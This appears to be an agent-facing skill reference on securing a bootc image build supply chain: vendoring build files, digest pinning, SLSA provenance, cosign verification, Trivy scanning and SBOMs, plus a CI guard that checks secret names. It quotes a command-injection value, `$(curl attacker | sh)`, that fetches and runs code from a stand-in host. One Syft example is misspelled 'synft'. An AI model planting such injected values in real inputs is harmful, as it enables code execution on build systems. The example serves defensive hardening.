---
name: supply-chain
description: Secures the bootc image build supply chain. Use when adding build inputs, signing or verifying images, configuring provenance, scanning images, or generating SBOMs. Covers vendoring external build files (Containerfiles, scripts), SLSA Build L2 posture and verification, cosign verify scoping, the cosign install upstream-pinning policy, shift-left CVE scanning with Trivy (including secret scanning), and SBOM attestation patterns.
metadata:
  type: reference
  context7-sources:
    - /sigstore/cosign
    - /containers/skopeo
    - /containers/buildah
    - /oras-project/oras
    - /anchore/syft
    - /anchore/grype
    - /aquasecurity/trivy
    - /renovatebot/renovate
    - /rhysd/actionlint
    - /sigstore/docs
---

# Supply Chain Security

Authoring and verification reference for the shared bootc-build action toolkit.

---

## Pattern: vendor external build instruction files

**Never fetch build instruction files (Containerfiles, scripts) from the network at build time.**
A mutable URL is a supply-chain attack vector — a compromised release asset runs arbitrary `RUN`
steps as `sudo` inside the OS image, then gets signed with a valid cosign signature and a clean SBOM.
The audit trail would show a fully legitimate image containing a backdoor.

### Rule

External build instruction files (e.g. `Containerfile.splitter` used by `chunka`) must be:

- **Vendored** into the action directory at a known commit, OR
- **Hash-verified** before use (`sha256sum -c`).

The vendored file path, its SHA-256, and the upstream version pin must all be bumped together in the
same commit on every version update.

### Implementation — chunka

`bootc-build/chunka/Containerfile.splitter` is vendored from the chunkah project. The action
references it by local path (`${{ github.action_path }}/Containerfile.splitter`) so no network
fetch happens at build time. The expected SHA-256 is recorded as `CHUNKAH_SHA256` beside `CHUNKAH_VERSION` in `action.yml`.

**Renovate tracking (fully automated):** `renovate.json` has a custom regex manager that watches
`bootc-build/chunka/action.yml` and opens a PR when a new `quay.io/coreos/chunkah` digest/tag
is available. The `.github/workflows/vendor-chunka-files.yml` workflow automatically downloads
the matching `Containerfile.splitter` from the chunkah GitHub release and verifies it against
`CHUNKAH_SHA256` before committing it back to the Renovate branch. The workflow never calculates
that checksum from the download and fails closed when it is missing or does not match.

**One manual step per chunkah upgrade:** a reviewer must set `CHUNKAH_SHA256` in `action.yml` to
the checksum for the new release, taken from independently reviewed upstream provenance, before
the vendor job can pass.

### Hardening the vendor workflow — the version it reads is attacker-controlled

`vendor-chunka-files.yml` holds `contents: write` **and** checks out the PR head, so the
`CHUNKAH_VERSION` it greps out of `bootc-build/chunka/action.yml` is whatever the PR author wrote.
Two constraints are load-bearing and must survive any edit:

- **Job `if:` must keep the head-repo check.** `startsWith(github.head_ref, 'renovate/')` is a
  *branch-name* test, not a trust boundary — any fork can push a branch called `renovate/x` and
  satisfy it. Pair it with
  `github.event.pull_request.head.repo.full_name == github.repository`. Renovate branches are
  always same-repo, so this costs nothing.
- **Validate the shape before use, and pass it via `env:`.** `grep -oP 'CHUNKAH_VERSION="\K[^"]+'`
  happily matches `v1.0.0$(curl attacker | sh)` — the character class only excludes `"`. Assert
  `^v[0-9]+\.[0-9]+\.[0-9]+$` at extraction time and fail the step with `::error::`. Then hand the
  value to shell as `env: VERSION: ${{ steps.version.outputs.version }}`, never inline in `run:`.

The regex is not just injection defence: the same value is spliced into the release-download URL
path, so an unvalidated tag can steer which artifact gets vendored and hash-stamped into
`action.yml`. Note it deliberately excludes pre-release tags — if chunkah ever ships one, the
workflow fails loudly at extraction instead of vendoring an unreviewed asset.

This is the general `env:` rule from [`composite-actions.md`](composite-actions.md) ("Passing
inputs to shell") applied to a *workflow* step rather than a composite action: step outputs fed
from PR-head content are untrusted input, and the `${{ }}` → `env:` move is what closes the
injection, because it stops the value being expanded before bash ever parses the script.

If the `Containerfile.splitter` changes in a way that requires coordinated changes to `action.yml`
(e.g. a new output format — this happened between v0.5.0 and v0.6.0 where `oci-archive:out.ociarchive`
became `oci:out`), the vendor workflow will commit the new file but CI may fail, signalling that
`action.yml` also needs a manual update. The skill file change and action.yml fix should be done in a
single follow-up commit on the Renovate branch before merging.

## When to Use

Use this skill when changing image build inputs, action downloads, signing, attestations, CVE or
secret scans, SBOM generation, or promotion verification.

## When NOT to Use

Do not use this skill as a substitute for consumer-specific release policy, or to treat a
report-only scan as proof that an image is vulnerability-free.

## Core Process

1. Inventory every external file, image, tool, credential, and registry boundary involved.
2. Pin immutable inputs and vendor or hash-verify downloaded build instructions.
3. Apply least-privilege permissions and scope signing identities to expected workflows.
4. Generate and attach SBOM and provenance artifacts using the repository's supported formats.
5. Verify signatures, attestations, and scan outputs at the promotion boundary.

## Common Rationalizations

- "The upstream URL is trusted." Mutable content can change independently of its release tag.
- "The image is signed, so it is safe." A signature proves origin, not policy or vulnerability
  status.
- "The scan can run after push." Post-push scanning permits known-bad content into the registry.

## Red Flags

- Network-fetched scripts or Containerfiles passed directly to a privileged build.
- Organization-wide cosign identity regexes or unscoped write permissions.
- Missing, empty, or stub scan/SBOM output treated as a successful security result.
- A platform digest used where a multi-architecture manifest index is required.
- A second cosign-install mechanism (composite action, forked copy) with no executing consumer — or one that skips the integrity checks the first mechanism advertises.

## Verification

- [ ] External build inputs are vendored or SHA-256 verified.
- [ ] Third-party actions and OCI images use immutable pins.
- [ ] Signing and attestation verification scopes match the intended repository and workflow.
- [ ] Scan, SBOM, and provenance outputs are present and checked before promotion.

---

## Pattern: pin OCI images to the manifest index digest, not a platform digest

When pinning a container image to a SHA-256 digest (e.g. `CHUNKAH_SHA` in `chunka`), always
use the **manifest index (multi-arch) digest**, not a platform-specific digest.

**Why this matters:**

- Renovate's `docker` datasource tracks the manifest index digest. If the code uses a
  platform-specific digest, Renovate will immediately open a follow-up PR to "upgrade" the same
  version — the digests differ even though the image hasn't changed.
- The index digest works across architectures: `podman`/`buildah` resolve it to the correct
  platform automatically. A platform-specific digest fails on a different arch.

**How to get the correct digest:**

```bash
# Gets the index digest (correct)
skopeo inspect --no-tags docker://quay.io/coreos/chunkah:v0.6.0 | jq -r .Digest
# or via curl:
curl -sI "https://quay.io/v2/coreos/chunkah/manifests/v0.6.0" \
  -H "Accept: application/vnd.oci.image.index.v1+json" | grep -i docker-content-digest
```

**How to spot the wrong digest:**

```bash
# Shows the index + per-platform digests
curl -s "https://quay.io/v2/coreos/chunkah/manifests/v0.6.0" \
  -H "Accept: application/vnd.oci.image.index.v1+json" | jq '.manifests[] | {platform, digest}'
# If your pinned SHA matches one of these platform entries, you have a platform digest — fix it.
```

---

## Pattern: run large CLI tools from their digest-pinned image, not `npm install -g`

A CI step that runs a published CLI with a deep dependency tree (e.g. `renovate-config-validator`)
must not install it with `npm install -g <pkg>@<version>`: only the top-level package version is
fixed, every transitive package resolves unverified on each run, and OpenSSF Scorecard flags it
under Pinned-Dependencies. When the upstream project ships an official image, run the tool from
that image as a `docker://` step pinned to the manifest index digest:

```yaml
- uses: docker://ghcr.io/renovatebot/renovate:<version>@sha256:<index-digest>
  with:
    args: renovate-config-validator --strict
```

- Renovate's `github-actions` manager extracts `uses: docker://` references (depType `docker`)
  and keeps both the tag and the digest current; no custom regex manager is needed.
- The step runs with the checked-out workspace as its working directory, so reusable workflows
  need no second checkout of this repo.
- Keep the image's own entrypoint and pass the binary in `args` when the entrypoint dispatches on
  `$1` (Renovate's `renovate-entrypoint.sh` does). Confirm with
  `skopeo inspect --config docker://<image> | jq .config.Entrypoint`.
- The step runs as the image's default user (not the runner user): it can read the workspace but
  must not need to write to it or to `$HOME`. Reproduce locally before relying on it:
  `podman run --rm -w /github/workspace -v "$PWD:/github/workspace" <image@digest> <args>`.

For small Python or Node tools without an official image, commit a hash-locked lockfile instead
(see `docs/skills/testing.md` → "Hash-locked Python requirements").

---

## Pattern: use `actions/attest-build-provenance` for SLSA provenance

Use `actions/attest-build-provenance` (not the generic `actions/attest`) for SLSA-compliant
build provenance. The generic `actions/attest` with no `predicate-type` or `sbom-path` creates a
cryptographically signed shell with **no payload** and does not satisfy SLSA Build L2.

`actions/attest-build-provenance` automatically emits the
`https://slsa.dev/provenance/v1` predicate from the OIDC token, capturing:

- Workflow ref and git SHA
- Build trigger event
- Runner environment

No additional secrets are required beyond the existing `id-token: write` +
`attestations: write` permissions already present in `reusable-build.yml`.

Keep the provenance step ahead of any optional step (SBOM, ORAS) in a
composite. A failed composite step skips every step after it, and callers run
`sign-and-publish` with `continue-on-error`, so a later provenance step can
vanish while the build stays green. projectbluefin/utah lost a week of
`:testing` promotions to exactly this (utah#1117).

For **GitHub-native SBOM attestation** (discoverable via `gh attestation verify`), use
`actions/attest` with `sbom-path` pointing to the Syft-generated SPDX-JSON file. This is
**complementary to** the ORAS referrer attachment — both are needed (ORAS for OCI-native consumers,
GitHub attestation store for GitHub-native consumers).

---

## SLSA Build L2 posture

### Scope

| Build path | SLSA Build L2 capable? |
|---|---|
| Path 1 — `reusable-build.yml` on **GitHub-hosted runners** | ✅ Yes |
| Path 2 — à la carte composite actions on **GitHub-hosted runners** | ✅ Yes (caller must add `actions/attest-build-provenance`) |
| Path 1 or 2 on **self-hosted runners** | ❌ No — self-hosted runners are outside the GitHub-controlled build platform |

SLSA Build L2 requires a **hosted build platform** that controls the build environment. Composite
actions are environment-agnostic — they run wherever the caller's workflow runs. Callers on
self-hosted runners do **not** get SLSA Build L2 provenance even with `attest-build-provenance`
in the workflow.

### Verification

To verify SLSA provenance for an image built via `reusable-build.yml` on GitHub-hosted runners:

```bash
gh attestation verify oci://ghcr.io/projectbluefin/bluefin@<digest> --repo projectbluefin/bluefin
```

Both attestation types should appear:
- `sigstore/cosign/predicate/sbom` — GitHub SBOM attestation (from `actions/attest` + `sbom-path`)
- `https://slsa.dev/provenance/v1` — SLSA Build L2 provenance (from `actions/attest-build-provenance`)

### Downstream enforcement policy

Signing without a verification policy is theater. Consumers should verify attestations at promotion
boundaries:

```yaml
# Example: verify attestation before promoting to production
- name: Verify SLSA provenance before promotion
  run: |
    gh attestation verify oci://${{ env.IMAGE_REGISTRY }}/${{ env.IMAGE_NAME }}@${{ env.DIGEST }} \
      --repo ${{ github.repository }}
```

Wire this into the promotion workflow immediately before the environment gate. The
`environment: production` gate must come **after** verification, not before.

---

## Pattern: scope cosign verify to specific repos

The `--certificate-identity-regexp` flag in `cosign verify` must be scoped to specific known
signing workflows, not the entire organization. An org-wide regexp
(`https://github.com/myorg/`) matches every workflow in every repo in the org — including
compromised repos.

The `sign-and-publish` action exposes a `certificate-identity-regexp` input with a default
scoped to known bluefin/aurora signing workflows:

```
https://github.com/projectbluefin/(bluefin|dakota|common|aurora|actions)/.github/workflows/
```

Callers outside the `projectbluefin` org must override this input with their own org prefix.

---

## Pattern: authenticate both Skopeo and Docker before `cosign verify`

`skopeo login` writes credentials to the containers/image auth file (`auth.json`), whereas `cosign`
reads Docker's `~/.docker/config.json`. On a public registry `cosign verify` succeeds anonymously,
which hides a missing Docker login until a caller uses a private registry package and fails with
`UNAUTHORIZED`.

Whenever a job authenticates to a registry before running `cosign verify`:

- Run both `skopeo login` and `docker login` against the normalized registry host using the existing
  job token over `--password-stdin` and `"$GITHUB_ACTOR"` (avoid inline `${{ github.actor }}`
  interpolation in `run:` blocks so zizmor's `template-injection` rule stays clean).
- Keep stderr visible on `skopeo inspect` and `cosign verify` (do not redirect `2>/dev/null` or
  `2>&1` to `/dev/null`) so registry authentication errors remain distinguishable from missing or
  invalid signatures in workflow logs.

---

## Pattern: gate the job on the image signature, not the whole composite

`reusable-build.yml` pushes the image before signing it, and wraps `sign-and-publish` in
`continue-on-error: true` so SBOM and attestation hiccups never block publishing. That flag
also masks `cosign sign` / `cosign verify` failures, which would leave a mutable release tag
pointing at an unsigned digest with a green run (#598).

The composite therefore exposes `image-signed` (set only after sign → verify → legacy `.sig`
assertion succeed, before any SBOM step). The workflow gives the step `id: sign` and follows it
with a `Fail if the pushed image is not signed` step that exits non-zero unless
`steps.sign.outputs.image-signed == 'true'`. SBOM/attestation stay best-effort; the signature
does not. Any new caller that wraps `sign-and-publish` in `continue-on-error` must add the same gate.

## Policy: cosign install is intentionally upstream-pinned

Cosign is installed in this repository with **exactly one mechanism**: the upstream
`sigstore/cosign-installer`, pinned to a full commit SHA with a released-version comment
and bumped by Renovate:

```yaml
uses: sigstore/cosign-installer@<full SHA> # <released version>
```

In-repo call sites:

- `bootc-build/setup-runner/action.yml`
- `bootc-build/sign-and-publish/action.yml`
- `.github/workflows/reusable-release-gate.yml`
- `.github/workflows/reusable-execute-release.yml`

There is deliberately **no** in-repo composite action for cosign installation.

### Do not reintroduce a second installer

A second install mechanism restates the trust policy for the binary that signs
every published image in multiple places at multiple strength levels — and unexercised
installers end up decorative.

If a hardened installer is needed, reintroduce it **with its first consumer in
the same PR**: migrate at least one call site above in the same commit. An installer
with no executing consumer is the anti-pattern this policy exists to prevent.

### Out-of-repo divergence rule

If a consuming repository maintains an unverified wrapper around `sigstore/cosign-installer`
that provides no stronger guarantees, do not copy or replicate that wrapper back into this repo.
Keep this repository strictly on direct, upstream-pinned `sigstore/cosign-installer` invocations.

---

## Pattern: shift-left CVE scanning

Run Trivy **per-arch in the matrix build job, before push** — not only on the final manifest
after push. Rationale:

- Each arch produces a distinct layer set; CRITICAL CVEs can exist in one arch but not the other.
- Scanning before push is the correct OpenSSF shift-left position: do not ship a known-critical
  image to the registry.
- CVE findings are report-only (`exit-code: 0`) on every event; non-PR `projectbluefin/*` builds can auto-file a GitHub issue instead of blocking the pipeline.

The `bootc-build/scan-image` composite action wraps `aquasecurity/trivy-action`, uploads
SARIF results to the GitHub Security tab (always, even when the scan passes), parses
Trivy JSON output for CRITICAL findings, and can optionally open a GitHub issue with the
affected packages, CVE IDs, installed versions, and fixed versions.

**Scanner versions:** Both scan steps set `version:` explicitly because the default in
`trivy-action` can lag behind Trivy's security releases. Renovate detects the action and
the scanner separately. The package rules in `.github/renovate.json5` use `git-tags` for
both repositories. When the GitHub API lookup fails, Renovate can read public tags with
`git ls-remote`. That lookup lacks release timestamps, so set
`minimumReleaseAgeBehaviour` to `timestamp-optional` on both rules. Otherwise Renovate
keeps undated updates pending indefinitely when a minimum release age applies.
Undated tags skip the three-day wait. Keep both scanner updates in a separate
group with `automerge: false` and `needs-owner-merge`. Match their original names
with `matchDepNames` after the lookup rules replace `packageName` with a Git URL.
Check that each update covers both steps and that the action's full commit SHA matches
the commit behind its version tag.

If the Dependency Dashboard reports a failed lookup, check both repositories' release tags
manually until a subsequent Renovate run clears the warnings. Syft versions are tracked
by a custom manager in the same configuration.

**Fail-closed on scan crashes:** when Trivy crashes (e.g. DB missing CPE indices for a new OS
family), it does not produce `trivy-results.json`. The summarize step treats a missing results
file as a **scan failure** (exit 1, `::error::` annotation), not as "no CVEs detected". This
ensures scan infrastructure failures are visible in CI rather than silently masked. The
`continue-on-error: true` on both the Trivy steps and the caller means the overall build is
never blocked — but the scan step is visibly red. See [trivy-db#435](https://github.com/aquasecurity/trivy-db/issues/435).

**Unsupported OS is not a clean scan:** if Trivy cannot identify the distro (OS family
`none`, e.g. Hummingbird-based images), it scans no OS packages at all. The summarize step
detects this from the JSON report and writes "OS packages not scanned: unsupported OS" to
the job summary plus a `::warning::` annotation. When adding a new base OS, check the scan
log for `Detected OS family=` before trusting an empty CVE report.

Wire it into `reusable-build.yml` between `Tag Images` and `Push to GHCR`:

```yaml
- name: Scan image for vulnerabilities
  uses: projectbluefin/actions/bootc-build/scan-image@<sha>
  with:
    image: ${{ env.IMAGE_NAME }}:${{ env.DEFAULT_TAG }}
    severity-threshold: ${{ inputs.scan-severity-threshold }}
    create-issue: ${{ github.event_name != 'pull_request' && github.repository_owner == 'projectbluefin' && 'true' || 'false' }}
    github-token: ${{ secrets.GITHUB_TOKEN }}
```

The `build_container` job must have `security-events: write` permission for SARIF upload.
If `create-issue` is enabled, it also needs `issues: write`.
The issue-creation path must deduplicate by CVE ID against open issues and only apply
labels that already exist in the caller repo.

**Org safety rule:** never enable `create-issue` for `ublue-os/*` consumers. Shared actions in
this repo may read from `ublue-os` repos, but they must not create issues, comments, PRs, or
other automated write traffic there. Gate issue creation on `github.repository_owner` so only
`projectbluefin/*` repos opt in by default.

### Secret scanning

`scan-image` also runs Trivy's secret scanner in two modes:

- **`scanners: vuln,secret`** — scans all filesystem layers for accidentally committed secrets
  (API keys, tokens, private keys, credential files).
- **`image-config-scanners: secret`** — scans the OCI image config for secrets baked into
  `ENV` instructions (e.g. `ENV SECRET_KEY=...` in a Containerfile). These survive layer
  squashing and are visible to anyone who pulls the image.

Both are additive to the existing vuln scan and are report-only on every event: a finding never
blocks a push. Secret findings appear as SARIF annotations in the GitHub Security tab alongside
CVEs. The summarize step also emits a `::warning::`, lists the rule and file in the job summary
(never the value) and sets the `secrets-found` output, so a finding stays visible when the SARIF
upload fails. The warning covers only severities in `severity-threshold`; Trivy rates private
keys HIGH, so add `HIGH` to the threshold to be warned about them.

**Important:** secret scanning is best-effort — Trivy detects high-entropy strings and known
secret patterns, but cannot catch all credential types. The primary defence against secrets
in images remains not putting them there (`detect-private-key` pre-commit hook +
`secrets:` block in Containerfiles replaced by runtime injection).

---

## Pattern: Syft SBOM generation for large images

Generating SBOMs inline with Syft on large bootc images (5+ GB) hits four failure modes.
All mitigations are live in `reusable-release.yml` (`generate_sbom_inline: true` path).

**Disk-full:** Syft's default pull downloads the full image to disk before scanning.
Use the `registry:` prefix to scan in-registry without pulling:

```bash
syft registry:ghcr.io/projectbluefin/bluefin:stable \
  --catalogers rpm \
  -o spdx-json=/tmp/sbom.spdx.json
```

**OOM:** Syft's default cataloger set scans every file type. Limit to `rpm` only for
Fedora-based bootc images — it captures all installed packages without touching binary content:

```bash
synft registry:... --catalogers rpm -o spdx-json=...
```

**Hang on rate-limit / transient errors:** Wrap Syft in `timeout` and fall back to a minimal
stub SBOM so the release pipeline continues rather than blocking:

```bash
if ! timeout 300 syft registry:... --catalogers rpm -o spdx-json=sbom.spdx.json 2>/dev/null; then
  echo '{"spdxVersion":"SPDX-2.3","dataLicense":"CC0-1.0","SPDXID":"SPDXRef-DOCUMENT","name":"stub","packages":[]}' \
    > sbom.spdx.json
  echo '::warning::Syft timed out — stub SBOM used'
fi
```

**Runner VM shutdown on catastrophic exhaustion:** Step-level `continue-on-error` and
timeouts do not survive when GitHub Actions terminates the runner VM outright (`##[error]The
runner has received a shutdown signal`), dropping all subsequent steps in that job. Isolate
inline Syft in its own `inline-sbom` job (`continue-on-error: true`, 20-minute timeout,
`contents: read`) uploading an artifact. The downstream `image-release` job downloads the
artifact with `continue-on-error: true` and falls back to a minimal valid SPDX document on
download failure, guaranteeing release creation survives runner loss (#681).

**GitHub Attestations 16MB limit:** GitHub's attestation API (`actions/attest`) rejects any
predicate or SBOM file exceeding 16MB (16,777,216 bytes). In bootc desktop images with ~1,800+
RPM packages, Syft's default inclusion of package-to-file relationships generates 100k+ graph
edges, ballooning the SPDX JSON to 35-50MB. Set `SYFT_RELATIONSHIPS_PACKAGE_FILE_OWNERSHIP="false"`
to eliminate file-ownership edges while preserving all packages, versions, and licenses (~85%
size reduction). Additionally, `sign-and-publish` guards against oversized files by checking
file size before invoking `actions/attest`, skipping GitHub attestation with a warning and
`continue-on-error: true` while preserving ORAS attach and Cosign signing.

**Do not** pass a local image name to Syft when the image was built by a `sudo buildah` process.
Syft runs as the unprivileged runner user and cannot see root's container storage. Always
push the image first and use the `registry:` prefix.

---

## Policy: PAT ban — no new unapproved secrets

**PATs (Personal Access Tokens) are banned.** Use `GITHUB_TOKEN` or GitHub App tokens instead.

### Approved secrets (frozen set)

Additions require a security review issue in `projectbluefin/common` before provisioning.

| Secret | Type | Scope |
|---|---|---|
| `GITHUB_TOKEN` | Built-in (automatic) | All repos |
| `MERGERAPTOR_APP_ID` + `MERGERAPTOR_PRIVATE_KEY` | GitHub App | common, dakota, bonedigger |
| `BLUEFINBOT_APP_ID` + `BLUEFINBOT_PRIVATE_KEY` | GitHub App | bluefin, bluefin-lts |
| `CASD_CLIENT_KEY` | TLS client cert for BST CAS | dakota |
| `SIGNING_SECRET` | Legacy cosign private key | common (pending keyless migration) |
| `DISCORD_RELEASES_WEBHOOK` | Discord webhook URL for `#releases` forum notifications | Callers of `reusable-execute-release.yml` (optional; notification is skipped when unset) |

Policy doc: [projectbluefin/common/docs/secrets-policy.md](https://github.com/projectbluefin/common/blob/main/docs/secrets-policy.md)

### CI enforcement

`pat-ban.yml` scans added YAML lines for `secrets.NAME`, `secrets['NAME']`,
and `secrets["NAME"]`, including lower-case and mixed-case spellings. Names
are normalized to upper case before exact allowlist comparison. Whitespace
between `secrets` and the access operator (`secrets ['NAME']`, `secrets . NAME`)
is valid expression syntax and is matched too. Dynamic bracket expressions inside
`${{ }}` are rejected because their secret names cannot be checked statically;
shell arrays outside an expression (`"${SECRETS[@]}"`) are not lookups and are
ignored.

The workflow also explicitly allows the existing reusable-workflow pass-through
inputs `TOKEN`, `APP_ID`, `PRIVATE_KEY`, and `RENOVATE_TOKEN`; these are
caller-provided inputs rather than new repository credentials. Keep this exception
list explicit and reviewed instead of exempting every newly declared input.

`reusable-sync-branches.yml` also passes an upper-case `GH_TOKEN` secret through
(`secrets.GH_TOKEN || github.token`). `GH_TOKEN` is not on the approved list, so a PR
that edits that line fails the guard until the name is approved here or renamed to `token`.

Run `python3 -m pytest tests/test_pat_ban.py` after editing the guard. These tests
execute its actual shell step against temporary Git histories, covering rejected
spellings, dynamic lookups, approved names, and ignored full-line comments.
The unit-test path filter includes the guard so workflow-only edits run the tests.

Reference: [GitHub context access syntax](https://docs.github.com/en/actions/reference/workflows-and-actions/contexts#available-contexts).

**When writing new workflows or composite actions that contain `secrets.XXX` patterns in comments:**
- Avoid the literal string `secrets.ANYTHING_UPPERCASE` in YAML comments — the scanner reads diff output including comment lines
- The scanner filters `^+[[:space:]]*#` lines, but only when the filter is correctly applied
- If you must document a secret name in a comment, write it without the `secrets.` prefix (e.g. `# GITHUB_TOKEN — built-in`)

### PACKAGES_TOKEN (removed)

`PACKAGES_TOKEN` was a legacy PAT that appeared as a fallback in `reusable-build.yml`:
```yaml
github-token: ${{ secrets.PACKAGES_TOKEN || secrets.GITHUB_TOKEN }}
```
No caller ever set it — it always fell through to `GITHUB_TOKEN`. It was removed. Do not re-introduce it.
